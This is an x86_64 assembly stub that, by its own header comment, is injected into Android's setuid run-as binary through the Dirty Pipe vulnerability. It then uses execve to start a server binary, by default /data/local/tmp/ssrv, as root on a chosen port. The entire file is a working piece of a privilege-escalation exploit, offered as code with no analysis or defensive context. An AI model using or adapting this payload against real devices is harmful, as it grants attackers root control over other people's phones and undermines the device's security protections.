/* stub_x86_64.S — tiny (<4KB) x86_64 stub injected into run-as via Dirty Pipe.
 * Runs as euid 0 (run-as is setuid) with SELinux off/permissive.
 * execve(argv[2] or "/data/local/tmp/ssrv", {path, argv[1](port), NULL}, {NULL})
 */
    .text
    .globl _start
_start:
    xorq %rdi, %rdi            /* srv = NULL */
    xorq %rsi, %rsi            /* port = NULL */
    movq (%rsp), %rax          /* argc */
    cmpq $2, %rax
    jl .Lgo
    movq 16(%rsp), %rsi        /* argv[1] = port */
    cmpq $3, %rax
    jl .Lgo
    movq 24(%rsp), %rdi        /* argv[2] = server path */
.Lgo:
    testq %rdi, %rdi
    jnz .Lhave
    leaq dflt(%rip), %rdi
.Lhave:
    pushq $0                   /* argv[2] = NULL */
    pushq %rsi                 /* argv[1] = port */
    pushq %rdi                 /* argv[0] = server path */
    movq %rsp, %rsi            /* rsi = argv */
    xorl %eax, %eax
    pushq %rax                 /* envp = { NULL } */
    movq %rsp, %rdx
    movl $59, %eax             /* execve */
    syscall
    movl $60, %eax             /* exit */
    movl $127, %edi
    syscall

    .section .rodata
dflt:
    .asciz "/data/local/tmp/ssrv"
